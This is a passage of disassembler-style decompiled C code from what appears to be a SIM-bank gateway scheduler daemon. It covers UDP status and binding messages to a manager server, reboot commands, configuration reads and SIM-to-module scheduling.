        if (*(int *)(local_28 + 0x20) == -1) {
          local_64 = -1;
        }
        else {
          local_64 = *(int *)(local_28 + 0x20) / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(local_28 + 4),local_64,local_68,
                   *(undefined4 *)(local_24 + 0x20),(int)*(char *)(local_28 + 0x18),
                   (int)*(char *)(local_28 + 0x19),(int)*(char *)(local_28 + 0x1a));
      }
      cli_update(param_1,param_2,1);
    }
  }
  return;
}



/* FUNCTION delete_dev @ 0804f329 */

void delete_dev(undefined4 *param_1,undefined4 param_2,undefined1 param_3)

{
  int iVar1;
  
  iVar1 = get_dev(*param_1,param_2,param_3);
  if (iVar1 != 0) {
    dev_destroy(iVar1);
  }
  return;
}



/* FUNCTION manager_send_msg @ 0804f365 */

void manager_send_msg(int param_1,undefined1 param_2)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_34;
  undefined1 local_30;
  undefined2 local_2e;
  undefined4 local_14;
  
  puVar3 = &local_34;
  for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  local_34 = 0x56781234;
  local_2e = 1;
  local_14 = 8;
  local_30 = param_2;
  sVar1 = sendto(*(int *)(param_1 + 4),&local_34,8,0x40,(sockaddr *)(param_1 + 0xc),
                 *(socklen_t *)(param_1 + 0x1c));
  if (sVar1 < 0) {
    dlog(0,"manager_send_msg","manager.c",0x17f,"send msg: %m");
  }
  return;
}



/* FUNCTION manager_keep_alive @ 0804f437 */

void manager_keep_alive(int param_1)

{
  manager_send_msg(param_1,4);
  start_timer(*(undefined4 *)(param_1 + 8),0xffffffff);
  return;
}



/* FUNCTION manager_startup @ 0804f468 */

void manager_startup(undefined4 param_1)

{
  manager_send_msg(param_1,5);
  return;
}



/* FUNCTION send_binding_info @ 0804f483 */

void send_binding_info(int param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  socklen_t __addr_len;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 local_34;
  undefined1 local_30;
  undefined2 local_2e;
  undefined4 local_2c;
  undefined4 local_28;
  size_t local_14;
  
  puVar3 = &local_34;
  for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  local_34 = 0x56781234;
  local_30 = 10;
  local_2c = param_3;
  local_28 = param_4;
  local_14 = 0x10;
  uVar4 = param_3;
  uVar5 = param_4;
  local_2e = param_2;
  dlog(0,"send_binding_info","manager.c",0x1a8,"binding gid=%d sim_id=%d, module_id=%d",param_2,
       param_3,param_4);
  __addr_len = *(socklen_t *)(param_1 + 0x1c);
  sVar1 = sendto(*(int *)(param_1 + 4),&local_34,local_14,0x40,(sockaddr *)(param_1 + 0xc),
                 __addr_len);
  if (sVar1 < 0) {
    dlog(0,"send_binding_info","manager.c",0x1aa,"Send binding info: %m",__addr_len,uVar4,uVar5);
  }
  if (local_scheduler != 0) {
    set_binding_info(param_2,param_3,param_4);
  }
  return;
}



/* FUNCTION send_sys_state @ 0804f5d9 */

void send_sys_state(int param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4,
                   byte *param_5)

{
  byte bVar1;
  ssize_t sVar2;
  uint uVar3;
  int iVar4;
  byte *pbVar5;
  byte *pbVar6;
  bool bVar7;
  bool bVar8;
  undefined4 local_98;
  undefined1 local_94;
  undefined2 local_92;
  undefined4 local_90;
  undefined4 local_8c;
  byte abStack_88 [112];
  size_t local_18;
  uint local_14;
  
  if (param_5 != (byte *)0x0) {
    uVar3 = 0xffffffff;
    pbVar5 = param_5;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      bVar1 = *pbVar5;
      pbVar5 = pbVar5 + 1;
    } while (bVar1 != 0);
    local_14 = ~uVar3 - 1;
    if (100 < (int)local_14) {
      local_14 = 100;
    }
    memset(&local_98,0,0x80);
    local_98 = 0x56781234;
    local_94 = 0x5b;
    local_90 = param_3;
    local_8c = param_4;
    pbVar5 = param_5;
    pbVar6 = abStack_88;
    for (uVar3 = local_14; uVar3 != 0; uVar3 = uVar3 - 1) {
      *pbVar6 = *pbVar5;
      pbVar5 = pbVar5 + 1;
      pbVar6 = pbVar6 + 1;
    }
    bVar7 = 0xffffffef < local_14;
    local_18 = local_14 + 0x10;
    bVar8 = local_18 == 0;
    iVar4 = 3;
    pbVar5 = param_5;
    pbVar6 = &DAT_08065000;
    do {
      if (iVar4 == 0) break;
      iVar4 = iVar4 + -1;
      bVar7 = *pbVar5 < *pbVar6;
      bVar8 = *pbVar5 == *pbVar6;
      pbVar5 = pbVar5 + 1;
      pbVar6 = pbVar6 + 1;
    } while (bVar8);
    local_92 = param_2;
    if ((!bVar7 && !bVar8) != bVar7) {
      dlog(0,"send_sys_state","manager.c",0x1d2,"sys state gid=%d sim_id=%d, module_id=%d %s",
           param_2,param_3,param_4,param_5);
    }
    sVar2 = sendto(*(int *)(param_1 + 4),&local_98,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                   *(socklen_t *)(param_1 + 0x1c));
    if (sVar2 < 0) {
      dlog(0,"send_sys_state","manager.c",0x1d4,"Send sysinfo info: %m");
    }
  }
  return;
}



/* FUNCTION send_module_utils @ 0804f7e2 */

void send_module_utils(int param_1,undefined4 param_2,char *param_3,undefined1 param_4)

{
  char cVar1;
  ssize_t sVar2;
  uint uVar3;
  int iVar4;
  char *pcVar5;
  char *pcVar6;
  socklen_t __addr_len;
  undefined4 local_98;
  undefined1 local_94;
  undefined4 local_90;
  char acStack_8c [116];
  size_t local_18;
  int local_14;
  
  if (param_3 != (char *)0x0) {
    uVar3 = 0xffffffff;
    pcVar5 = param_3;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar5;
      pcVar5 = pcVar5 + 1;
    } while (cVar1 != '\0');
    local_14 = ~uVar3 - 1;
    if (100 < local_14) {
      local_14 = 100;
    }
    memset(&local_98,0,0x80);
    local_98 = 0x56781234;
    local_90 = param_2;
    pcVar5 = param_3;
    pcVar6 = acStack_8c;
    for (iVar4 = local_14; iVar4 != 0; iVar4 = iVar4 + -1) {
      *pcVar6 = *pcVar5;
      pcVar5 = pcVar5 + 1;
      pcVar6 = pcVar6 + 1;
    }
    local_18 = local_14 + 0xc;
    local_94 = param_4;
    dlog(0,"send_module_utils","manager.c",500,"sys state mid=%d %s",param_2,param_3);
    __addr_len = *(socklen_t *)(param_1 + 0x1c);
    sVar2 = sendto(*(int *)(param_1 + 4),&local_98,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                   __addr_len);
    if (sVar2 < 0) {
      dlog(0,"send_module_utils","manager.c",0x1f6,"Send binding info: %m",__addr_len,param_3);
    }
  }
  return;
}



/* FUNCTION send_sim_imsi @ 0804f964 */

void send_sim_imsi(int param_1,undefined4 param_2,char *param_3)

{
  char cVar1;
  ssize_t sVar2;
  uint uVar3;
  int iVar4;
  char *pcVar5;
  undefined4 local_98;
  undefined1 local_94;
  undefined4 local_90;
  char acStack_8c [116];
  size_t local_18;
  int local_14;
  
  if (param_3 != (char *)0x0) {
    uVar3 = 0xffffffff;
    pcVar5 = param_3;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar5;
      pcVar5 = pcVar5 + 1;
    } while (cVar1 != '\0');
    local_14 = ~uVar3 - 1;
    if (100 < local_14) {
      local_14 = 100;
    }
    memset(&local_98,0,0x80);
    local_98 = 0x56781234;
    local_94 = 0x5e;
    local_90 = param_2;
    pcVar5 = acStack_8c;
    for (iVar4 = local_14; iVar4 != 0; iVar4 = iVar4 + -1) {
      *pcVar5 = *param_3;
      param_3 = param_3 + 1;
      pcVar5 = pcVar5 + 1;
    }
    local_18 = local_14 + 0xc;
    sVar2 = sendto(*(int *)(param_1 + 4),&local_98,local_18,0x40,(sockaddr *)(param_1 + 0xc),
                   *(socklen_t *)(param_1 + 0x1c));
    if (sVar2 < 0) {
      dlog(0,"send_sim_imsi","manager.c",0x217,"Send binding info: %m");
    }
  }
  return;
}



/* FUNCTION send_dev_state @ 0804faaa */

void send_dev_state(int param_1,undefined4 param_2,undefined1 param_3,undefined1 param_4)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_34;
  undefined1 local_30;
  undefined4 local_2c;
  undefined1 local_28;
  undefined4 local_14;
  
  puVar3 = &local_34;
  for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  local_34 = 0x56781234;
  local_2c = param_2;
  local_14 = 0x10;
  local_30 = param_4;
  local_28 = param_3;
  sVar1 = sendto(*(int *)(param_1 + 4),&local_34,0x10,0x40,(sockaddr *)(param_1 + 0xc),
                 *(socklen_t *)(param_1 + 0x1c));
  if (sVar1 < 0) {
    dlog(0,"send_dev_state","manager.c",0x235,"Send dev state: %m");
  }
  return;
}



/* FUNCTION send_dev_nettest_result @ 0804fb8f */

void send_dev_nettest_result
               (int param_1,undefined4 param_2,undefined1 param_3,undefined1 param_4,
               undefined1 param_5,undefined1 param_6,undefined1 param_7,undefined1 param_8,
               undefined4 param_9)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_34;
  undefined1 local_30;
  undefined4 local_2c;
  undefined1 local_28;
  undefined1 local_27;
  undefined1 local_26;
  undefined1 local_25;
  undefined1 local_24;
  undefined1 local_23;
  undefined4 local_20;
  undefined4 local_14;
  
  puVar3 = &local_34;
  for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  local_34 = 0x56781234;
  local_30 = 0x46;
  local_2c = param_2;
  local_20 = param_9;
  local_14 = 0x18;
  local_28 = param_3;
  local_27 = param_4;
  local_26 = param_5;
  local_25 = param_6;
  local_24 = param_7;
  local_23 = param_8;
  sVar1 = sendto(*(int *)(param_1 + 4),&local_34,0x18,0x40,(sockaddr *)(param_1 + 0xc),
                 *(socklen_t *)(param_1 + 0x1c));
  if (sVar1 < 0) {
    dlog(0,"send_dev_nettest_result","manager.c",0x25e,"Send dev state: %m");
  }
  return;
}



/* FUNCTION send_dev_called_time @ 0804fce0 */

void send_dev_called_time
               (int param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
               undefined4 param_5,undefined4 param_6,undefined4 param_7,undefined4 param_8)

{
  ssize_t sVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 local_54;
  undefined1 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_14;
  
  puVar3 = &local_54;
  for (iVar2 = 0x10; iVar2 != 0; iVar2 = iVar2 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  local_54 = 0x56781234;
  local_50 = 0x3c;
  local_4c = param_2;
  local_48 = param_3;
  local_44 = param_4;
  local_40 = param_5;
  local_3c = param_6;
  local_38 = param_7;
  local_34 = param_8;
  local_14 = 0x24;
  sVar1 = sendto(*(int *)(param_1 + 4),&local_54,0x24,0x40,(sockaddr *)(param_1 + 0xc),
                 *(socklen_t *)(param_1 + 0x1c));
  if (sVar1 < 0) {
    dlog(0,"send_dev_called_time","manager.c",0x286,"Send dev state: %m");
  }
  return;
}



/* FUNCTION report_manager_state @ 0804fdf6 */

void report_manager_state(int *param_1)

{
  int iVar1;
  int iVar2;
  undefined4 local_20;
  undefined4 local_1c;
  int local_14;
  
  iVar1 = *param_1;
  for (local_14 = datalist_first(*(undefined4 *)(iVar1 + 0x20)); local_14 != 0;
      local_14 = datalist_next(local_14)) {
    iVar2 = datalist_itdata(local_14);
    if (*(char *)(iVar2 + 0x27) == '\x15') {
      local_20 = 0x15;
    }
    else {
      local_20 = 0x14;
    }
    send_dev_state(*(undefined4 *)(iVar1 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),
                   *(undefined1 *)(iVar2 + 0x26),local_20);
    if (*(int *)(iVar2 + 0x54) != 0) {
      send_binding_info(*(undefined4 *)(iVar1 + 0x2c),*(undefined2 *)(iVar2 + 0x20),
                        *(undefined4 *)(*(int *)(iVar2 + 0x54) + 0x1c),*(undefined4 *)(iVar2 + 0x1c)
                       );
    }
    if (*(int *)(iVar2 + 0x68) == 0x1f) {
      local_1c = 0x1f;
    }
    else {
      local_1c = 0x1e;
    }
    send_dev_state(*(undefined4 *)(iVar1 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),
                   *(undefined1 *)(iVar2 + 0x26),local_1c);
  }
  for (local_14 = datalist_first(*(undefined4 *)(iVar1 + 0x1c)); local_14 != 0;
      local_14 = datalist_next(local_14)) {
    iVar2 = datalist_itdata(local_14);
    send_dev_state(*(undefined4 *)(iVar1 + 0x2c),*(undefined4 *)(iVar2 + 0x1c),
                   *(undefined1 *)(iVar2 + 0x26),0xb);
  }
  return;
}



/* FUNCTION machine_reboot @ 0804ff77 */

void machine_reboot(int *param_1,uint param_2,char param_3)

{
  int iVar1;
  undefined4 local_1c;
  int local_c;
  
  if (param_3 == '\x01') {
    local_1c = *(undefined4 *)(*param_1 + 0x1c);
  }
  else {
    local_1c = *(undefined4 *)(*param_1 + 0x20);
  }
  local_c = datalist_first(local_1c);
  while( true ) {
    if (local_c == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_c);
    if (*(uint *)(iVar1 + 0x1c) / 100 == param_2) break;
    local_c = datalist_next(local_c);
  }
  dlog(0,"machine_reboot","manager.c",0x2a4,"cli %d machine reboot",*(undefined4 *)(iVar1 + 0x1c));
  send_ctl_msg(iVar1,0x3c,0,0,1);
  cli_expiry(iVar1);
  return;
}



/* FUNCTION module_reboot @ 0805006a */

void module_reboot(int *param_1,int param_2)

{
  int iVar1;
  int local_c;
  
  local_c = datalist_first(*(undefined4 *)(*param_1 + 0x20));
  while( true ) {
    if (local_c == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_c);
    if (*(int *)(iVar1 + 0x1c) == param_2) break;
    local_c = datalist_next(local_c);
  }
  dlog(0,"module_reboot","manager.c",0x2b4,"cli %d module reboot",*(undefined4 *)(iVar1 + 0x1c));
  send_ctl_msg(iVar1,0x3d,0,0,1);
  cli_expiry(iVar1);
  return;
}



/* FUNCTION server_setting @ 0805012f */

void server_setting(int param_1)

{
  uint16_t uVar1;
  int iVar2;
  undefined4 *puVar3;
  int local_9c;
  undefined4 local_98;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_8c;
  char *local_18;
  char *local_14;
  char *local_10;
  ulong local_c;
  
  local_9c = 0x80;
  local_c = 0xdade;
  local_18 = (char *)app_getopt("server",0);
  if (local_18 == (char *)0x0) {
    local_18 = "127.0.0.1";
  }
  local_10 = strchr(local_18,0x3a);
  if (local_10 != (char *)0x0) {
    local_c = strtoul(local_10 + 1,(char **)0x0,0);
    *local_10 = '\0';
  }
  local_14 = (char *)app_getopt(&DAT_08065131,0);
  if (local_14 != (char *)0x0) {
    local_c = strtoul(local_14,(char **)0x0,0);
  }
  dlog(0,"server_setting","manager.c",0x2d0,"manager svr=%s port=%d",local_18,local_c);
  puVar3 = &local_98;
  for (iVar2 = local_9c; iVar2 != 0; iVar2 = iVar2 + -1) {
    *(undefined1 *)puVar3 = 0;
    puVar3 = (undefined4 *)((int)puVar3 + 1);
  }
  iVar2 = sock_aton(local_18,&local_98,&local_9c);
  if (iVar2 == 0) {
    *(undefined4 *)(param_1 + 0xc) = local_98;
    *(undefined4 *)(param_1 + 0x10) = local_94;
    *(undefined4 *)(param_1 + 0x14) = local_90;
    *(undefined4 *)(param_1 + 0x18) = local_8c;
    *(int *)(param_1 + 0x1c) = local_9c;
    uVar1 = htons((uint16_t)local_c);
    *(uint16_t *)(param_1 + 0xe) = uVar1;
    manager_startup(param_1);
    start_timer(*(undefined4 *)(param_1 + 8),0xffffffff);
  }
  return;
}



/* FUNCTION local_schedule_create @ 080502d0 */

void local_schedule_create(undefined4 *param_1)

{
  byte *pbVar1;
  char *pcVar2;
  ulong uVar3;
  int iVar4;
  byte *pbVar5;
  bool bVar6;
  bool bVar7;
  char *local_3c;
  ulong local_38;
  uint local_30;
  int local_2c;
  ulong local_28;
  ulong local_24;
  uint local_1c;
  int local_18;
  uint local_14;
  
  local_2c = 0xa8c0;
  local_28 = 0x3c;
  local_24 = 0;
  local_14 = 0;
  pbVar1 = (byte *)getsyscfg("SMB_MODE");
  bVar6 = false;
  bVar7 = pbVar1 == (byte *)0x0;
  if (!bVar7) {
    iVar4 = 4;
    pbVar5 = &DAT_08065156;
    do {
      if (iVar4 == 0) break;
      iVar4 = iVar4 + -1;
      bVar6 = *pbVar1 < *pbVar5;
      bVar7 = *pbVar1 == *pbVar5;
      pbVar1 = pbVar1 + 1;
      pbVar5 = pbVar5 + 1;
    } while (bVar7);
    if ((!bVar6 && !bVar7) == bVar6) {
      local_scheduler = 1;
      clean_all_machines_info();
      local_1c = 1;
      while( true ) {
        local_30 = 0;
        local_38 = 0;
        local_3c = (char *)0x0;
        if (8 < (int)local_1c) break;
        pcVar2 = (char *)get_syscfg("M%d_ID",local_1c);
        if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
          local_38 = strtoul(pcVar2,(char **)0x0,0);
        }
        pcVar2 = (char *)get_syscfg("M%d_AID",local_1c);
        if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
          local_30 = strtoul(pcVar2,(char **)0x0,0);
        }
        pcVar2 = (char *)get_syscfg("M%d_LINE",local_1c);
        if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
          local_24 = strtoul(pcVar2,(char **)0x0,0);
        }
        pcVar2 = (char *)get_syscfg("M%d_KEY",local_1c);
        if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
          local_3c = pcVar2;
        }
        if ((local_38 == 0) || (local_3c == (char *)0x0)) {
          local_14 = local_14 + local_24;
        }
        else {
          for (local_18 = 1; local_18 < (int)(local_24 + 1); local_18 = local_18 + 1) {
            local_14 = local_14 + 1;
            dev_update(*param_1,local_38 * 100 + local_18,1,local_30 & 0xffff,local_14 & 0xffff,2,0,
                       0,0xffffffff,1,0,0,0,0,local_3c);
          }
        }
        local_1c = local_1c + 1;
      }
      pcVar2 = (char *)getsyscfg("SCHE_SMB_ID");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        local_38 = strtoul(pcVar2,(char **)0x0,0);
      }
      pcVar2 = (char *)getsyscfg("SCHE_SMB_KEY");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        local_3c = pcVar2;
      }
      for (local_1c = 1; (int)local_1c < 0x21; local_1c = local_1c + 1) {
        dev_update(*param_1,local_38 * 100 + local_1c,1,1,local_1c & 0xffff,1,0,0,0xffffffff,1,0,0,0
                   ,0,local_3c);
      }
      pcVar2 = (char *)getsyscfg("WORK_INT");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        uVar3 = strtoul(pcVar2,(char **)0x0,0);
        local_2c = uVar3 * 0x3c;
      }
      pcVar2 = (char *)getsyscfg("SLEEP_INT");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        local_28 = strtoul(pcVar2,(char **)0x0,0);
      }
      pcVar2 = (char *)getsyscfg("RD_IMEI");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        strtoul(pcVar2,(char **)0x0,0);
      }
      pbVar1 = (byte *)getsyscfg("SCHE_MODE");
      bVar6 = false;
      bVar7 = pbVar1 == (byte *)0x0;
      if (!bVar7) {
        iVar4 = 6;
        pbVar5 = (byte *)"fixed";
        do {
          if (iVar4 == 0) break;
          iVar4 = iVar4 + -1;
          bVar6 = *pbVar1 < *pbVar5;
          bVar7 = *pbVar1 == *pbVar5;
          pbVar1 = pbVar1 + 1;
          pbVar5 = pbVar5 + 1;
        } while (bVar7);
        if ((!bVar6 && !bVar7) == bVar6) {
          sche_mode = 1;
        }
      }
      if (sche_mode == 0) {
        group_schedule_update(*param_1,1,0,local_2c,local_28,0);
      }
    }
  }
  return;
}



/* FUNCTION manager_create @ 080507d1 */

undefined4 * manager_create(undefined4 param_1)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *local_1c;
  
  local_1c = malloc(0x20);
  if (local_1c == (undefined4 *)0x0) {
    logsyserr(0,"manager_create","manager.c",0x319);
    local_1c = (undefined4 *)0x0;
  }
  else {
    puVar3 = local_1c;
    for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
    *local_1c = param_1;
    uVar1 = socket_init(0xdad4);
    local_1c[1] = uVar1;
    if ((int)local_1c[1] < 0) {
      free(local_1c);
      dlog(0,"manager_create","manager.c",0x321,"listen sock failed!: %m");
      local_1c = (undefined4 *)0x0;
    }
    else {
      register_sock(local_1c[1],1,local_1c,manager_callback);
      uVar1 = _create_timer(60000,local_1c,manager_keep_alive,"manager_keep_alive");
      local_1c[2] = uVar1;
      server_setting(local_1c);
      local_schedule_create(local_1c);
      send_sys_state(local_1c,0,0,0,"smb_scheduler start");
    }
  }
  return local_1c;
}



/* FUNCTION set_binding_info @ 0805093d */

void set_binding_info(undefined4 param_1,uint param_2,uint param_3)

{
  char local_64 [32];
  char local_44 [32];
  char *local_24;
  uint local_20;
  int local_1c;
  int local_18;
  ulong local_14;
  uint local_10;
  uint local_c;
  ulong local_8;
  
  local_20 = param_2 % 100;
  if (param_3 == 0) {
    for (local_1c = 1; local_1c < 9; local_1c = local_1c + 1) {
      for (local_18 = 1; local_18 < 9; local_18 = local_18 + 1) {
        local_24 = (char *)get_syscfg("TM%d_LINE%d_BINDING",local_1c,local_18);
        if (((local_24 != (char *)0x0) && (*local_24 != '\0')) &&
           (local_8 = strtoul(local_24 + 9,(char **)0x0,0), local_8 == local_20)) {
          sprintf(local_44,"TM%d_LINE%d_BINDING",local_1c,local_18);
          setsyscfg(local_44,&DAT_0806522c);
          break;
        }
      }
    }
  }
  else {
    local_14 = 0;
    local_10 = param_3 % 100;
    local_c = param_3 / 100;
    for (local_1c = 1; local_1c < 9; local_1c = local_1c + 1) {
      local_24 = (char *)get_syscfg("M%d_ID",local_1c);
      if (((local_24 != (char *)0x0) && (*local_24 != '\0')) &&
         (local_14 = strtoul(local_24,(char **)0x0,0), local_c == local_14)) {
        sprintf(local_44,"TM%d_LINE%d_BINDING",local_1c,local_10);
        sprintf(local_64,"SIM Slot %d",local_20);
        setsyscfg(local_44,local_64);
        return;
      }
    }
  }
  return;
}



/* FUNCTION set_module_state @ 08050b48 */

void set_module_state(uint param_1,undefined4 param_2)

{
  char local_38 [32];
  char *local_18;
  uint local_14;
  uint local_10;
  int local_c;
  uint local_8;
  
  local_14 = param_1 % 100;
  local_10 = param_1 / 100;
  local_8 = 0;
  local_c = 1;
  while( true ) {
    if (8 < local_c) {
      return;
    }
    local_18 = (char *)get_syscfg("M%d_ID",local_c);
    if ((local_18 != (char *)0x0) && (*local_18 != '\0')) {
      local_8 = strtoul(local_18,(char **)0x0,0);
    }
    if (local_10 == local_8) break;
    local_c = local_c + 1;
  }
  sprintf(local_38,"TM%d_LINE%d_LOGIN",local_c,local_14);
  setsyscfg(local_38,param_2);
  return;
}



/* FUNCTION clean_all_machines_info @ 08050c31 */

void clean_all_machines_info(void)

{
  char local_2c [32];
  int local_c;
  int local_8;
  
  for (local_c = 1; local_c < 9; local_c = local_c + 1) {
    for (local_8 = 1; local_8 < 9; local_8 = local_8 + 1) {
      sprintf(local_2c,"TM%d_LINE%d_BINDING",local_c,local_8);
      setsyscfg(local_2c,&DAT_0806522c);
    }
  }
  for (local_c = 1; local_c < 9; local_c = local_c + 1) {
    for (local_8 = 1; local_8 < 9; local_8 = local_8 + 1) {
      sprintf(local_2c,"TM%d_LINE%d_LOGIN",local_c,local_8);
      setsyscfg(local_2c,"Offline");
    }
  }
  return;
}



/* FUNCTION fixed_binding @ 08050ced */

void fixed_binding(int param_1,int param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int local_18;
  int local_14;
  
  local_14 = 0;
  local_18 = datalist_first(*(undefined4 *)(param_1 + 0x24));
  do {
    if (local_18 == 0) {
LAB_08050d8a:
      local_18 = datalist_first(*(undefined4 *)(param_1 + 0x28));
      while( true ) {
        if (local_18 == 0) {
          return;
        }
        iVar2 = datalist_itdata(local_18);
        if ((param_3 != 0) && (*(int *)(iVar2 + 4) == param_3)) break;
        if ((param_3 == 0) && (*(int *)(iVar2 + 4) == local_14)) {
          iVar1 = *(int *)(iVar2 + 0x14);
          *(undefined4 *)(iVar2 + 0x14) = 0;
          if (iVar1 == 0) {
            return;
          }
          cli_update(param_1,0,2);
          return;
        }
        local_18 = datalist_next(local_18);
      }
      iVar1 = *(int *)(iVar2 + 0x14);
      *(int *)(iVar2 + 0x14) = param_2;
      if (iVar1 == param_2) {
        return;
      }
      cli_update(param_1,param_3,2);
      return;
    }
    iVar2 = datalist_itdata(local_18);
    if (*(int *)(iVar2 + 4) == param_2) {
      if (param_3 == 0) {
        local_14 = *(int *)(iVar2 + 0x14);
      }
      iVar1 = *(int *)(iVar2 + 0x14);
      *(int *)(iVar2 + 0x14) = param_3;
      if (iVar1 != param_3) {
        cli_update(param_1,param_2,1);
      }
      goto LAB_08050d8a;
    }
    local_18 = datalist_next(local_18);
  } while( true );
}



/* FUNCTION _scheduler @ 08050e68 */

void _scheduler(int param_1)

{
  char cVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  char *pcVar6;
  int local_90;
  int local_8c;
  int local_7c;
  int local_78;
  int local_68;
  int local_64;
  int local_58;
  int local_54;
  int local_50;
  int *local_44;
  uint local_40;
  int local_38;
  undefined4 local_34;
  int local_28;
  undefined4 local_24;
  int local_1c;
  undefined4 local_18;
  
  local_58 = datalist_first(*(undefined4 *)(param_1 + 0x20));
LAB_080522a4:
  if (local_58 == 0) {
    return;
  }
  piVar2 = (int *)datalist_itdata(local_58);
  iVar3 = get_group_by_id((short)piVar2[8]);
  if ((((iVar3 != 0) && (*(char *)(iVar3 + 0x1d) != '\0')) && (piVar2[0x15] == 0)) &&
     ((piVar2[0x17] == 0 && ((short)piVar2[8] != 0)))) {
    local_44 = (int *)0x0;
    local_40 = 0;
    for (local_54 = datalist_first(*(undefined4 *)(param_1 + 0x1c)); local_54 != 0;
        local_54 = datalist_next(local_54)) {
      piVar4 = (int *)datalist_itdata(local_54);
      if ((((piVar4[0x15] == 0) && (piVar4[0x17] == 0)) &&
          (((short)piVar4[8] == (short)piVar2[8] &&
           (((char)piVar4[0x1f] != '\0' && (piVar4[0x1b] != 0)))))) &&
         (((*(short *)((int)piVar2 + 0x22) == 0 && ((int *)piVar2[0x16] != piVar4)) ||
          ((short)piVar4[0x22] != *(short *)((int)piVar2 + 0x22))))) {
        if (local_44 == (int *)0x0) {
          local_40 = piVar4[0x23];
          local_44 = piVar4;
        }
        else if ((uint)piVar4[0x23] < local_40) {
          local_44 = piVar4;
        }
      }
    }
    if (local_44 == (int *)0x0) {
      if (((piVar2[0x16] != 0) && (*(int *)(piVar2[0x16] + 0x6c) != 0)) &&
         (*(int *)(piVar2[0x16] + 0x54) == 0)) {
        for (local_50 = datalist_first(*(undefined4 *)(param_1 + 0x20)); local_50 != 0;
            local_50 = datalist_next(local_50)) {
          piVar4 = (int *)datalist_itdata(local_50);
          if (((piVar4 != piVar2) && (piVar4[0x15] == 0)) &&
             ((((piVar4[0x16] != 0 &&
                ((piVar2[0x16] != piVar4[0x16] && (*(int *)(piVar4[0x16] + 0x54) == 0)))) &&
               (*(char *)(piVar4[0x16] + 0x7c) != '\0')) &&
              ((((*(int *)(piVar4[0x16] + 0x6c) != 0 && (piVar4[0x17] == 0)) &&
                ((short)piVar4[8] == (short)piVar2[8])) &&
               (((*(short *)((int)piVar2 + 0x22) != 0 &&
                 (*(short *)((int)piVar4 + 0x22) != *(short *)((int)piVar2 + 0x22))) ||
                (*(short *)((int)piVar2 + 0x22) == 0)))))))) {
            if ((piVar4[0x16] != 0) && (piVar2[0x16] != 0)) {
              piVar2[0x17] = 0;
              piVar2[0x15] = piVar4[0x16];
              *(undefined4 *)(piVar2[0x15] + 0x5c) = 0;
              send_sys_state(*(undefined4 *)(*piVar2 + 0x2c),(short)piVar2[8],
                             *(undefined4 *)(piVar2[0x15] + 0x1c),0,"SIM sleep 0");
              *(int **)(piVar2[0x15] + 0x54) = piVar2;
              *(undefined2 *)(piVar2[0x15] + 0x88) = *(undefined2 *)((int)piVar2 + 0x22);
              *(int *)(piVar2[0x15] + 0x8c) = *(int *)(piVar2[0x15] + 0x8c) + 1;
              *(undefined1 *)(piVar2 + 0x24) = *(undefined1 *)(piVar2[0x15] + 0x90);
              if (0xfffffff0 < *(uint *)(piVar2[0x15] + 0x8c)) {
                clear_sim_binding_count(param_1,(short)piVar2[8]);
              }
              stop_timer(piVar2[6]);
              piVar4[0x17] = 0;
              piVar4[0x15] = piVar2[0x16];
              *(undefined4 *)(piVar4[0x15] + 0x5c) = 0;
              send_sys_state(*(undefined4 *)(*piVar4 + 0x2c),(short)piVar4[8],
                             *(undefined4 *)(piVar4[0x15] + 0x1c),0,"SIM sleep 0");
              *(int **)(piVar4[0x15] + 0x54) = piVar4;
              *(undefined2 *)(piVar4[0x15] + 0x88) = *(undefined2 *)((int)piVar4 + 0x22);
